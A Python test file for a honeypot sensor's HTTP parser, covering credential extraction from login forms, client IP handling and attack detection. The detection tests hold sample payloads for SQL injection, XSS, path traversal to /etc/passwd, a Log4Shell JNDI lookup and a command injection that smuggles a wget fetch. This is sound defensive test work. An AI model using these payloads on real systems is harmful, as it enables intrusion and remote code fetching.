from honeynest_sensor.http.parser import (
    client_ip,
    detect_hints,
    extract_credentials,
    interesting_headers,
    parse_form_body,
)


def test_parse_form_and_extract_wordpress_credentials():
    form = parse_form_body(
        b"log=admin&pwd=hunter2&wp-submit=Log+In", "application/x-www-form-urlencoded"
    )
    assert extract_credentials(form) == ("admin", "hunter2")


def test_extract_credentials_variants():
    assert extract_credentials({"pma_username": "root", "pma_password": ""}) == ("root", None)
    assert extract_credentials({"Email": "a@b.c", "Pass": "x"}) == ("a@b.c", "x")
    assert extract_credentials({"q": "search"}) == (None, None)


def test_non_form_bodies_ignored():
    assert parse_form_body(b'{"user":"x"}', "application/json") == {}


def test_detect_hints():
    assert "sqli" in detect_hints("/item?id=1' OR '1'='1")
    assert "sqli" in detect_hints("/q?x=1%20UNION%20SELECT%20password%20FROM%20users")
    assert "xss" in detect_hints("/s?q=<script>alert(1)</script>")
    assert "traversal" in detect_hints("/download?f=../../../../etc/passwd")
    assert "log4shell" in detect_hints("", "${jndi:ldap://x.example/a}")
    assert "cmdi" in detect_hints("/ping?host=127.0.0.1;wget http://x/y")
    assert "scanner_path" in detect_hints("/.env")
    assert detect_hints("/index.html") == []


def test_client_ip_trusts_xff_only_when_enabled():
    assert client_ip("10.0.0.2", "198.51.100.7", trust_xff=False) == "10.0.0.2"
    assert client_ip("10.0.0.2", "198.51.100.7, 10.0.0.1", trust_xff=True) == "198.51.100.7"
    assert client_ip("10.0.0.2", "not-an-ip", trust_xff=True) == "10.0.0.2"
    assert client_ip(None, None, trust_xff=False) == "0.0.0.0"


def test_interesting_headers_capped():
    h = interesting_headers({"host": "x", "cookie": "a" * 1000, "x-secret": "no"})
    assert h["host"] == "x" and len(h["cookie"]) == 256 and "x-secret" not in h
